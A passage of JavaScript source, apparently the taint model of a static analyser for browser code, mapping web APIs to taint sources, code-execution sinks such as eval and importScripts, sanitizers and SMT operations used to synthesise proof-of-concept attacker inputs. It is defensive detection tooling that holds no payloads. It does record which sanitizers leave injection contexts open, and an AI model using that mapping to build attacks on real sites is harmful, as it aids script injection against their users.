        splice:      { returnType: 'Array' },
        join:        { returnType: 'String' },
        map:         { returnType: 'Array' },
        filter:      { returnType: 'Array' },
        forEach:     {},
        reduce:      {},
        reduceRight: {},
        flat:        { returnType: 'Array' },
        flatMap:     { returnType: 'Array' },
        includes:    { returnType: 'Boolean' },
        some:        { returnType: 'Boolean' },
        every:       { returnType: 'Boolean' },
        find:        {},
        findIndex:   { returnType: 'Number' },
        findLast:    {},
        findLastIndex: { returnType: 'Number' },
        reverse:     { returnType: 'Array' },
        sort:        { returnType: 'Array' },
        toReversed:  { returnType: 'Array' },
        toSorted:    { returnType: 'Array' },
        toSpliced:   { returnType: 'Array' },
        with:        { returnType: 'Array' },
        at:          {},
        fill:        { returnType: 'Array' },
        copyWithin:  { returnType: 'Array' },
        entries:     {},
        keys:        {},
        values:      {},
      },
    },
    RegExp: {
      extends: 'Object',
      props: {
        source:    { readType: 'String' },
        flags:     { readType: 'String' },
        global:    { readType: 'Boolean' },
        ignoreCase:{ readType: 'Boolean' },
        multiline: { readType: 'Boolean' },
        lastIndex: { readType: 'Number' },
      },
      methods: {
        test:     { args: [{}], returnType: 'Boolean' },
        exec:     { args: [{}] },
        toString: { returnType: 'String' },
      },
    },
    Date:    { extends: 'Object' },
    Error:   { extends: 'Object', props: { message: { readType: 'String' }, name: { readType: 'String' }, stack: { readType: 'String' } } },
    Map:     { extends: 'Object', props: { size: { readType: 'Number' } } },
    Set:     { extends: 'Object', props: { size: { readType: 'Number' } } },
    WeakMap: { extends: 'Object' },
    WeakSet: { extends: 'Object' },
    WeakRef: { extends: 'Object' },
    ArrayBuffer: { extends: 'Object' },
    DataView:    { extends: 'Object' },
    Boolean: {},
    Number:  {},
    Symbol:  {},
    BigInt:  {},
    XMLHttpRequest: {
      extends: 'EventTarget',
      props: {
        responseText:     { source: 'network', readType: 'String' },
        response:         { source: 'network' },
        responseXML:      { source: 'network' },
        status:           {},
        statusText:       {},
        withCredentials:  { readType: 'Boolean' },
        readyState:       {},
        responseType:     { readType: 'String' },
        responseURL:      { source: 'url', readType: 'String' },
        timeout:          {},
        upload:           { readType: 'EventTarget' },
        onload:           {},
        onerror:          {},
        onabort:          {},
        ontimeout:        {},
        onreadystatechange: {},
      },
      methods: {
        open: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', urlArg: 1, methodArg: 0 },
        },
        send: {
          args: [{}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', xhrOp: 'send' },
        },
        setRequestHeader: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'XMLHttpRequest', xhrOp: 'setRequestHeader' },
        },
        getResponseHeader: { args: [{}], returnType: 'String' },
        abort:           {},
      },
    },
    WebSocket: {
      extends: 'EventTarget',
      methods: {
        send:  { args: [{}] },
        close: {},
      },
    },
    EventSource: {
      extends: 'EventTarget',
      methods: {
        close: {},
      },
    },

    // --- String (for label-preserving string methods) ---
    //
    // `smtOp` names a string-theory operation understood by
    // `applySmtCallOp` in src/transfer.js. When the receiver has
    // a formula and the arg formulas are available, the call's
    // return value is given a derived SMT formula so downstream
    // path-condition composition and PoC synthesis can solve for
    // a concrete attacker input. Descriptors WITHOUT `smtOp` fall
    // back to the opaque-with-labels behaviour and, if a taint
    // flow reaches a sink without a valueFormula, raise an
    // `unsolvable-math` assumption naming the unmodelled op.
    // `facts` declares which sanitizer / guard facts of the receiver
    // still hold for the result (src/taint-facts.js `propagate`):
    //   'identity'  same string (also trim*: the URL parser strips the
    //               same leading whitespace; repeat)
    //   'case'      ASCII case mapping
    //   'substring' any contiguous part of the receiver
    // A method without `facts` DROPS them — `replace`, `concat`, the
    // `pad*` methods get precise handling in the string builtins;
    // `normalize` can compose `<` out of compatibility characters.
    String: {
      methods: {
        slice:       { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'slice', facts: 'substring' },
        substring:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'substring', facts: 'substring' },
        substr:      { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'substr', facts: 'substring' },
        toLowerCase: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsToLowerCase', facts: 'case' },
        toUpperCase: { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsToUpperCase', facts: 'case' },
        trim:        { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrim', facts: 'identity' },
        trimStart:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimStart', facts: 'identity' },
        trimLeft:    { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimStart', facts: 'identity' },
        trimEnd:     { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimEnd', facts: 'identity' },
        trimRight:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'jsTrimEnd', facts: 'identity' },
        charAt:      { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'charAt', facts: 'substring' },
        at:          { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'at', facts: 'substring' },
        concat:      { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'concat'      },
        repeat:      { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'unmodelled:repeat', facts: 'identity' },
        replace:     { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'replace'     },
        replaceAll:  { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'replaceAll'  },
        padStart:    { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'unmodelled:padStart' },
        padEnd:      { returnType: 'String', preservesLabelsFromReceiver: true, preservesLabelsFromArgs: true, smtOp: 'unmodelled:padEnd'   },
        normalize:   { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'unmodelled:normalize' },
        split:       { preservesLabelsFromReceiver: true, smtOp: 'unmodelled:split', facts: 'substring' },
        indexOf:     { returnType: 'Number', smtOp: 'indexOf'   },
        lastIndexOf: { returnType: 'Number', smtOp: 'unmodelled:lastIndexOf' },
        includes:    { returnType: 'Boolean', smtOp: 'includes'   },
        startsWith:  { returnType: 'Boolean', smtOp: 'startsWith' },
        endsWith:    { returnType: 'Boolean', smtOp: 'endsWith'   },
        toString:    { returnType: 'String', preservesLabelsFromReceiver: true, smtOp: 'identity', facts: 'identity' },
      },
      props: {
        length: { smtOp: 'length' },
      },
    },

    // --- Global callables ---
    GlobalEval: {
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        effect: { kind: 'code-eval', form: 'eval', codeArg: 0 },
      },
    },
    GlobalFunctionCtor: {
      construct: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
      },
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
        restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
        effect: { kind: 'code-eval', form: 'function-ctor' },
      },
    },
    GlobalSetTimeout: {
      // Arg 0 is either a code-string (sink: 'code') or a
      // callback function. callbackArgs: [0] tells the engine
      // to walk the callback when it's a function value.
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }, {}],
        callbackArgs: [0],
        callbackExtraArgsFrom: 2,
        effect: { kind: 'code-eval', form: 'timer', timerName: 'setTimeout', codeArg: 0 },
      },
    },
    GlobalSetInterval: {
      call: {
        args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }, {}],
        callbackArgs: [0],
        callbackExtraArgsFrom: 2,
        effect: { kind: 'code-eval', form: 'timer', timerName: 'setInterval', codeArg: 0 },
      },
    },
    GlobalFetch: {
      // `fetch(...)` returns Promise<Response>. The walker
      // attaches `innerType: 'Response'` to the result chain
      // so `.then(r => r.json())` types `r` as Response. The
      // `source: 'network'` label is applied to the Promise
      // itself (matches the legacy TAINT_SOURCE_CALLS
      // behaviour that treats the call result as attacker-
      // influenced data).
      call: {
        source: 'network',
        returnType: 'Promise',
        innerType: 'Response',
        effect: { kind: 'network-request', transport: 'fetch', urlArg: 0, initArg: 1 },
      },
    },
    GlobalXMLHttpRequestCtor: {
      construct: { source: 'network', returnType: 'XMLHttpRequest' },
    },
    // Constructor singletons for common instance types. These
    // let `new FileReader()` / `new WebSocket(url)` / etc.
    // resolve to their instance type at binding-tag time.
    GlobalFileReaderCtor: {
      construct: { returnType: 'FileReader' },
    },
    GlobalWebSocketCtor: {
      construct: {
        source: 'network',
        returnType: 'WebSocket',
        effect: { kind: 'network-request', transport: 'WebSocket', urlArg: 0 },
      },
    },
    GlobalEventSourceCtor: {
      construct: {
        source: 'network',
        returnType: 'EventSource',
        effect: { kind: 'network-request', transport: 'EventSource', urlArg: 0 },
      },
    },
    GlobalURLCtor: {
      builtinName: 'URL',
      construct: { returnType: 'URL' },
      methods: {
        createObjectURL: { args: [{}], returnType: 'String', preservesLabelsFromArg: 0 },
        revokeObjectURL: { args: [{}] },
        parse:           { args: [{}, {}], returnType: 'URL' },
        canParse:        { args: [{}, {}], returnType: 'Boolean' },
      },
    },
    GlobalBlobCtor: {
      construct: { returnType: 'Blob', preservesLabelsFromArg: 0 },
    },
    GlobalFileCtor: {
      construct: { returnType: 'File', preservesLabelsFromArg: 0 },
    },
    GlobalImportScripts: {
      call: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        restSink: { sink: 'url', severity: 'high', exploit: 'url-script' },
        effect: { kind: 'resource-load', resourceType: 'script', allArgs: true },
      },
    },
    GlobalImport: {
      call: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        returnType: 'Promise',
        effect: { kind: 'resource-load', resourceType: 'script', urlArg: 0 },
      },
    },
    GlobalURLSearchParamsCtor: {
      construct: { returnType: 'URLSearchParams' },
    },
    // URL instances — props carry the `url` label because
    // constructing a URL from any string doesn't sanitize it.
    URL: {
      props: {
        href:     { source: 'url', readType: 'String' },
        hash:     { source: 'url', readType: 'String' },
        search:   { source: 'url', readType: 'String' },
        pathname: { source: 'url', readType: 'String' },
        host:     { source: 'url', readType: 'String' },
        hostname: { source: 'url', readType: 'String' },
        origin:   { source: 'url', readType: 'String' },
        port:     { source: 'url', readType: 'String' },
        protocol: { source: 'url', readType: 'String' },
        searchParams: { readType: 'URLSearchParams', delivery: 'location-search' },
      },
      methods: {
        toString: { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
        toJSON:   { returnType: 'String', preservesLabelsFromReceiver: true, facts: 'identity' },
      },
    },
    // URLSearchParams: iterating / reading query-string
    // values produces url-labelled strings.
    URLSearchParams: {
      methods: {
        get:      { source: 'url', returnType: 'String', delivery: 'location-search' },
        getAll:   { source: 'url', delivery: 'location-search' },
        keys:     {},
        values:   { source: 'url', delivery: 'location-search' },
        entries:  { source: 'url', delivery: 'location-search' },
        has:      {},
        set:      {},
        append:   {},
        delete:   {},
        forEach:  { args: [{}], callbackArgs: [0] },
        toString: { source: 'url', returnType: 'String', delivery: 'location-search' },
      },
    },
    // Blob / File: opaque file content.
    Blob: {
      methods: {
        text:      { source: 'file', returnType: 'Promise' },
        arrayBuffer: { source: 'file', returnType: 'Promise' },
        stream:    { source: 'file' },
        slice:     { returnType: 'Blob', preservesLabelsFromReceiver: true },
      },
    },
    File: {
      extends: 'Blob',
      props: {
        name:         { source: 'file', readType: 'String' },
        lastModified: {},
      },
    },
    FileList: {
      iteratesType: 'File',
      methods: {
        item: { returnType: 'File' },
      },
    },
    // FormData: form submission payload.
    FormData: {
      methods: {
        get:    { source: 'postMessage', returnType: 'String' },
        getAll: { source: 'postMessage' },
        has:    {},
        keys:   {},
        values: { source: 'postMessage' },
        entries:{ source: 'postMessage' },
        forEach:{ args: [{}], callbackArgs: [0] },
        append: {}, set: {}, delete: {},
      },
    },
    GlobalFormDataCtor: {
      construct: { returnType: 'FormData' },
    },
    // Headers: HTTP header access. Response headers carry
    // server-controlled data so they're network-labelled.
    Headers: {
      methods: {
        get:    { source: 'network', returnType: 'String' },
        has:    {},
        keys:   {},
        values: { source: 'network' },
        entries:{ source: 'network' },
        forEach:{ args: [{}], callbackArgs: [0] },
        append: {}, set: {}, delete: {},
      },
    },
    GlobalHeadersCtor: {
      construct: { returnType: 'Headers' },
    },
    // BroadcastChannel: cross-tab messaging, equivalent to
    // window.postMessage from a security standpoint.
    BroadcastChannel: {
      extends: 'EventTarget',
      props: {
        name: { readType: 'String' },
      },
      methods: {
        postMessage: { args: [{}] },
        close: {},
      },
    },
    GlobalBroadcastChannelCtor: {
      construct: { returnType: 'BroadcastChannel' },
    },
    // MessagePort: postMessage channel.
    MessagePort: {
      extends: 'EventTarget',
      methods: {
        postMessage: { args: [{}] },
        start: {}, close: {},
      },
    },
    // Worker / SharedWorker / ServiceWorker: postMessage channels.
    Worker: {
      extends: 'EventTarget',
      methods: {
        postMessage: { args: [{}] },
        terminate: {},
      },
    },
    GlobalWorkerCtor: {
      construct: {
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
        returnType: 'Worker',
        effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
      },
    },
    IDBObjectStore: {
      methods: {
        get: { source: 'storage' },
        put: {},
        add: {},
        delete: {},
      },
    },
    CacheStorage: {
      methods: {
        match: { source: 'storage' },
        open: {},
        has: {},
        delete: {},
      },
    },
    // Decoders propagate labels from argument 0 without falsely
    // tainting pure string literals like `atob("aGVsbG8=")`.
    GlobalDecodeURIComponent: {
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
    },
    GlobalDecodeURI: {
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
    },
    GlobalAtob: {
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
    },
    // Context-scoped sanitizers: `sanitizer: true` marks known
    // sanitizers, and `sanitizes` lists the FACTS their output carries
    // (or `'all'` for numeric/boolean casts, whose result is not a
    // string at all). An entry starting with '@' names a fact bundle of
    // src/taint-facts.js — the encoder's exact output alphabet — from
    // which the engine derives, per insertion context, whether the
    // value is inert: `encodeURIComponent` output contains `'` `(` `)`
    // (unsafe in a single-quoted attribute, as code, or after
    // `javascript:`), `encodeURI` output additionally `: / & = ; #`.
    GlobalEncodeURIComponent: { call: { returnType: 'String', sanitizer: true, sanitizes: ['@encodeURIComponent'] } },
    GlobalEncodeURI:          { call: { returnType: 'String', sanitizer: true, sanitizes: ['@encodeURI'] } },
    GlobalEscape:             { call: { returnType: 'String', sanitizer: true, sanitizes: ['@escape'] } },
    GlobalBtoa:               { call: { returnType: 'String', sanitizer: true, sanitizes: ['@base64'] } },
    GlobalParseInt:           { call: { sanitizer: true, sanitizes: 'all' } },
    GlobalParseFloat:         { call: { sanitizer: true, sanitizes: 'all' } },
    GlobalIsNaN:              { call: { sanitizer: true, sanitizes: 'all' } },
    GlobalIsFinite:           { call: { sanitizer: true, sanitizes: 'all' } },
    GlobalBigInt:             { builtinName: 'BigInt', call: { sanitizer: true, sanitizes: 'all' } },
    GlobalNumber: {
      builtinName: 'Number',
      call: { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
      construct: { returnType: 'Number' },
      methods: {
        parseInt:      { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        parseFloat:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        isFinite:      { returnType: 'Boolean', sanitizer: true, sanitizes: 'all' },
        isInteger:     { returnType: 'Boolean', sanitizer: true, sanitizes: 'all' },
        isNaN:         { returnType: 'Boolean', sanitizer: true, sanitizes: 'all' },
        isSafeInteger: { returnType: 'Boolean', sanitizer: true, sanitizes: 'all' },
      },
    },
    GlobalBoolean:            { builtinName: 'Boolean', call: { returnType: 'Boolean', sanitizer: true, sanitizes: 'all' }, construct: { returnType: 'Boolean' } },
    GlobalMath: {
      builtinName: 'Math',
      methods: {
        abs:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        acos:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        acosh:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        asin:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        asinh:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        atan:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        atan2:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        atanh:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        cbrt:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        ceil:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        clz32:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        cos:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        cosh:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        exp:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        expm1:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        floor:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        fround: { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        hypot:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        imul:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        log:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        log1p:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        log2:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        log10:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        max:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        min:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        pow:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        random: { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        round:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        sign:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        sin:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        sinh:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        sqrt:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        tan:    { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        tanh:   { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
        trunc:  { returnType: 'Number', sanitizer: true, sanitizes: 'all' },
      },
    },
    GlobalObjectCtor: {
      builtinName: 'Object',
      call: { returnType: 'Object' },
      construct: { returnType: 'Object' },
      methods: {
        getPrototypeOf:           { returnType: 'Object' },
        setPrototypeOf:           { returnType: 'Object', mutatesArgs: [0] },
        keys:                     { returnType: 'Array' },
        values:                   { returnType: 'Array' },
        entries:                  { returnType: 'Array' },
        assign:                   { returnType: 'Object', mutatesArgs: [0] },
        create:                   { returnType: 'Object' },
        defineProperty:           { returnType: 'Object', mutatesArgs: [0] },
        defineProperties:         { returnType: 'Object', mutatesArgs: [0] },
        freeze:                   { returnType: 'Object' },
        seal:                     { returnType: 'Object' },
        isFrozen:                 { returnType: 'Boolean' },
        isSealed:                 { returnType: 'Boolean' },
        is:                       { returnType: 'Boolean' },
        fromEntries:              { returnType: 'Object' },
        hasOwn:                   { returnType: 'Boolean' },
        getOwnPropertyNames:       { returnType: 'Array' },
        getOwnPropertyDescriptor:  { returnType: 'Object' },
        getOwnPropertyDescriptors: { returnType: 'Object' },
        groupBy:                  { returnType: 'Object' },
      },
    },
    GlobalArrayCtor: {
      builtinName: 'Array',
      call: { returnType: 'Array' },
      construct: { returnType: 'Array' },
      methods: {
        isArray: { returnType: 'Boolean' },
        from:    { returnType: 'Array' },
        of:      { returnType: 'Array' },
      },
    },
    GlobalStringCtor: {
      builtinName: 'String',
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
      construct: { returnType: 'String', preservesLabelsFromArg: 0 },
      methods: {
        fromCharCode:  { returnType: 'String' },
        fromCodePoint: { returnType: 'String' },
        raw:           { returnType: 'String' },
      },
    },
    GlobalJSON: {
      builtinName: 'JSON',
      methods: {
        parse:     { preservesLabelsFromArg: 0 },
        stringify: { returnType: 'String', preservesLabelsFromArg: 0 },
      },
    },
    GlobalPromiseCtor: {
      builtinName: 'Promise',
      construct: { returnType: 'Promise' },
      methods: {
        resolve:       { returnType: 'Promise' },
        reject:        { returnType: 'Promise' },
        all:           { returnType: 'Promise' },
        allSettled:    { returnType: 'Promise' },
        race:          { returnType: 'Promise' },
        any:           { returnType: 'Promise' },
        withResolvers: { returnType: 'Object' },
        try:           { returnType: 'Promise' },
      },
    },
    GlobalRegExpCtor: {
      builtinName: 'RegExp',
      call: { returnType: 'RegExp' },
      construct: { returnType: 'RegExp' },
      methods: {
        escape: { returnType: 'String', preservesLabelsFromArg: 0 },
      },
    },
    GlobalDateCtor: {
      builtinName: 'Date',
      call: { returnType: 'String' },
      construct: { returnType: 'Date' },
      methods: {
        now:   { returnType: 'Number' },
        parse: { returnType: 'Number' },
        UTC:   { returnType: 'Number' },
      },
    },
    GlobalErrorCtor:          { builtinName: 'Error',          call: { returnType: 'Error' }, construct: { returnType: 'Error' }, methods: { captureStackTrace: { args: [{}, {}] } } },
    GlobalTypeErrorCtor:      { builtinName: 'TypeError',      call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalRangeErrorCtor:     { builtinName: 'RangeError',     call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalSyntaxErrorCtor:    { builtinName: 'SyntaxError',    call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalReferenceErrorCtor: { builtinName: 'ReferenceError', call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalURIErrorCtor:       { builtinName: 'URIError',       call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalEvalErrorCtor:      { builtinName: 'EvalError',      call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalAggregateErrorCtor: { builtinName: 'AggregateError', call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalMapCtor: {
      builtinName: 'Map',
      construct: { returnType: 'Map' },
      methods: { groupBy: { returnType: 'Map' } },
    },
    GlobalSetCtor:            { builtinName: 'Set',     construct: { returnType: 'Set' } },
    GlobalWeakMapCtor:        { builtinName: 'WeakMap', construct: { returnType: 'WeakMap' } },
    GlobalWeakSetCtor:        { builtinName: 'WeakSet', construct: { returnType: 'WeakSet' } },
    GlobalWeakRefCtor:        { builtinName: 'WeakRef', construct: { returnType: 'WeakRef' } },
    GlobalProxyCtor: {
      builtinName: 'Proxy',
      construct: { returnType: 'Object' },
      methods: { revocable: { returnType: 'Object' } },
    },
    GlobalReflect: {
      builtinName: 'Reflect',
      methods: {
        get:            {},
        set:            { returnType: 'Boolean', mutatesArgs: [0] },
        has:            { returnType: 'Boolean' },
        deleteProperty: { returnType: 'Boolean' },
        apply:          {},
        construct:      { returnType: 'Object' },
        ownKeys:        { returnType: 'Array' },
        getPrototypeOf: { returnType: 'Object' },
        setPrototypeOf: { returnType: 'Boolean', mutatesArgs: [0] },
        defineProperty: { returnType: 'Boolean', mutatesArgs: [0] },
        getOwnPropertyDescriptor: { returnType: 'Object' },
        isExtensible:   { returnType: 'Boolean' },
        preventExtensions: { returnType: 'Boolean' },
      },
    },
    GlobalSymbolCtor: {
      builtinName: 'Symbol',
      call: { returnType: 'Symbol' },
      props: {
        iterator:           { readType: 'Symbol' },
        asyncIterator:      { readType: 'Symbol' },
        toStringTag:        { readType: 'Symbol' },
        toPrimitive:        { readType: 'Symbol' },
        hasInstance:        { readType: 'Symbol' },
        species:            { readType: 'Symbol' },
        isConcatSpreadable: { readType: 'Symbol' },
        match:              { readType: 'Symbol' },
        matchAll:           { readType: 'Symbol' },
        replace:            { readType: 'Symbol' },
        search:             { readType: 'Symbol' },
        split:              { readType: 'Symbol' },
        unscopables:        { readType: 'Symbol' },
        dispose:            { readType: 'Symbol' },
        asyncDispose:       { readType: 'Symbol' },
      },
      methods: { for: { returnType: 'Symbol' }, keyFor: { returnType: 'String' } },
    },
    Iterator: {
      extends: 'Object',
      methods: {
        next:    { returnType: 'Object' },
        return:  { returnType: 'Object' },
        throw:   { returnType: 'Object' },
        map:     { returnType: 'Iterator' },
        filter:  { returnType: 'Iterator' },
        take:    { returnType: 'Iterator' },
        drop:    { returnType: 'Iterator' },
        flatMap: { returnType: 'Iterator' },
        reduce:  {},
        toArray: { returnType: 'Array' },
        forEach: {},
        some:    { returnType: 'Boolean' },
        every:   { returnType: 'Boolean' },
        find:    {},
      },
    },
    GlobalIteratorCtor: {
      builtinName: 'Iterator',
      methods: {
        from: { returnType: 'Iterator' },
      },
    },
    GlobalQueueMicrotask:     { call: { args: [{}], callbackArgs: [0] } },
    GlobalResponseCtor:       { builtinName: 'Response', construct: { returnType: 'Response' }, methods: { json: { returnType: 'Response' }, error: { returnType: 'Response' }, redirect: { returnType: 'Response' } } },
    ReadableStream:           { extends: 'Object', props: { locked: { readType: 'Boolean' } }, methods: { getReader: { returnType: 'Object' }, cancel: { returnType: 'Promise' }, pipeThrough: { returnType: 'ReadableStream' }, pipeTo: { returnType: 'Promise' }, tee: { returnType: 'Array' } } },
    WritableStream:           { extends: 'Object', props: { locked: { readType: 'Boolean' } }, methods: { getWriter: { returnType: 'Object' }, abort: { returnType: 'Promise' }, close: { returnType: 'Promise' } } },
    TransformStream:          { extends: 'Object', props: { readable: { readType: 'ReadableStream' }, writable: { readType: 'WritableStream' } } },
    GlobalReadableStreamCtor: { builtinName: 'ReadableStream',  construct: { returnType: 'ReadableStream' } },
    GlobalWritableStreamCtor: { builtinName: 'WritableStream',  construct: { returnType: 'WritableStream' } },
    GlobalTransformStreamCtor:{ builtinName: 'TransformStream', construct: { returnType: 'TransformStream' } },
    AbortSignal:              { extends: 'EventTarget', props: { aborted: { readType: 'Boolean' }, reason: {} }, methods: { throwIfAborted: {} } },
    AbortController:          { extends: 'Object', props: { signal: { readType: 'AbortSignal' } }, methods: { abort: {} } },
    GlobalAbortControllerCtor:{ builtinName: 'AbortController', construct: { returnType: 'AbortController' } },
    GlobalAbortSignalCtor:    { builtinName: 'AbortSignal',     methods: { abort: { returnType: 'AbortSignal' }, timeout: { returnType: 'AbortSignal' }, any: { returnType: 'AbortSignal' } } },
    GlobalEventCtor:          { builtinName: 'Event',       construct: { returnType: 'Event' } },
    GlobalCustomEventCtor:    { builtinName: 'CustomEvent', construct: { returnType: 'CustomEvent' } },
    GlobalArrayBufferCtor:    { builtinName: 'ArrayBuffer', construct: { returnType: 'ArrayBuffer' }, methods: { isView: { returnType: 'Boolean' } } },
    GlobalSharedArrayBufferCtor: { builtinName: 'SharedArrayBuffer', construct: { returnType: 'ArrayBuffer' } },
    GlobalDataViewCtor:       { builtinName: 'DataView',    construct: { returnType: 'DataView' } },
    GlobalUint8ArrayCtor:     { builtinName: 'Uint8Array',  construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalInt8ArrayCtor:      { builtinName: 'Int8Array',   construct: { returnType: 'Uint8Array' } },
    GlobalUint8ClampedArrayCtor: { builtinName: 'Uint8ClampedArray', construct: { returnType: 'Uint8Array' } },
    GlobalInt16ArrayCtor:     { builtinName: 'Int16Array',  construct: { returnType: 'Uint8Array' } },
    GlobalUint16ArrayCtor:    { builtinName: 'Uint16Array', construct: { returnType: 'Uint8Array' } },
    GlobalInt32ArrayCtor:     { builtinName: 'Int32Array',  construct: { returnType: 'Uint8Array' } },
    GlobalUint32ArrayCtor:    { builtinName: 'Uint32Array', construct: { returnType: 'Uint8Array' } },
    GlobalFloat32ArrayCtor:   { builtinName: 'Float32Array',construct: { returnType: 'Uint8Array' } },
    GlobalFloat64ArrayCtor:   { builtinName: 'Float64Array',construct: { returnType: 'Uint8Array' } },
    GlobalBigInt64ArrayCtor:  { builtinName: 'BigInt64Array',construct: { returnType: 'Uint8Array' } },
    GlobalBigUint64ArrayCtor: { builtinName: 'BigUint64Array',construct: { returnType: 'Uint8Array' } },
    // DOMPurify is an object whose .sanitize() method neutralises
    // HTML taint labels, yielding a string safe for innerHTML
    // (but NOT for code/eval or navigation sinks).
    DOMPurify: {
      methods: {
        sanitize: { returnType: 'String', sanitizer: true, sanitizes: ['@markup'] },
      },
    },
    GlobalImageCtor: {
      construct: { returnType: 'HTMLImageElement' },
    },
    Request: {
      extends: 'Object',
      props: {
        url:         { readType: 'String' },
        method:      { readType: 'String' },
        headers:     { readType: 'Headers' },
        body:        { readType: 'ReadableStream' },
        bodyUsed:    { readType: 'Boolean' },
        signal:      { readType: 'AbortSignal' },
        mode:        { readType: 'String' },
        credentials: { readType: 'String' },
        cache:       { readType: 'String' },
        redirect:    { readType: 'String' },
        referrer:    { readType: 'String' },
        integrity:   { readType: 'String' },
      },
      methods: {
        clone:       { returnType: 'Request' },
        text:        { returnType: 'Promise', innerType: 'String' },
        json:        { returnType: 'Promise', innerType: 'Object' },
        blob:        { returnType: 'Promise', innerType: 'Blob' },
        arrayBuffer: { returnType: 'Promise', innerType: 'ArrayBuffer' },
        formData:    { returnType: 'Promise', innerType: 'FormData' },
        bytes:       { returnType: 'Promise', innerType: 'Uint8Array' },
      },
    },
    GlobalRequestCtor: {
      construct: {
        returnType: 'Request',
        effect: { kind: 'network-request', transport: 'Request', urlArg: 0, initArg: 1 },
      },
    },
    SharedWorker: {
      extends: 'EventTarget',
    },
    GlobalSharedWorkerCtor: {
      construct: {
        returnType: 'SharedWorker',
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }, {}],
        effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
      },
    },
    MessageChannel: {
      props: {
        port1: { readType: 'MessagePort' },
